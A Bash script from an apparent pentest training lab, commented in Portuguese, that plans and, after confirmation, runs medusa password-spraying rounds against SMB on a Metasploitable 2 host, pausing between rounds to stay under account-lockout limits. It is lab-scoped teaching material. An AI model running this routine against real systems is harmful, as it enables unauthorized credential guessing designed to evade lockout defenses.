#!/usr/bin/env bash
# Cenário 3 - Password spraying em SMB (Samba do Metasploitable 2).
# Em vez de muitas senhas contra um usuário, testa poucas senhas prováveis
# contra vários usuários enumerados, com pausa entre as rodadas para não
# disparar bloqueio de conta. Veja docs/04-cenario-smb-password-spraying.md.
set -euo pipefail
cd "$(dirname "$0")/.."
source scripts/lib_lab.sh

IP_ALVO="${IP_ALVO:-192.168.56.101}"
validar_ip_do_lab "$IP_ALVO"

echo "Rodadas de password spraying planejadas contra $IP_ALVO:"
while IFS= read -r senha; do
  [[ -z "$senha" ]] && continue
  echo "  medusa -h $IP_ALVO -U wordlists/users-lab.txt -p '$senha' -M smbnt -t 2 -O evidencias/medusa-smb.log"
done < wordlists/spraying-lab.txt

if quer_executar "${1:-}" && exigir_confirmacao; then
  mkdir -p evidencias
  primeira=1
  while IFS= read -r senha; do
    [[ -z "$senha" ]] && continue
    if [[ "$primeira" -eq 0 ]]; then
      echo "Pausa de 30s entre rodadas (respeita a janela de bloqueio de conta)."
      sleep 30
    fi
    primeira=0
    medusa -h "$IP_ALVO" -U wordlists/users-lab.txt -p "$senha" \
      -M smbnt -t 2 -O evidencias/medusa-smb.log || true
  done < wordlists/spraying-lab.txt
fi
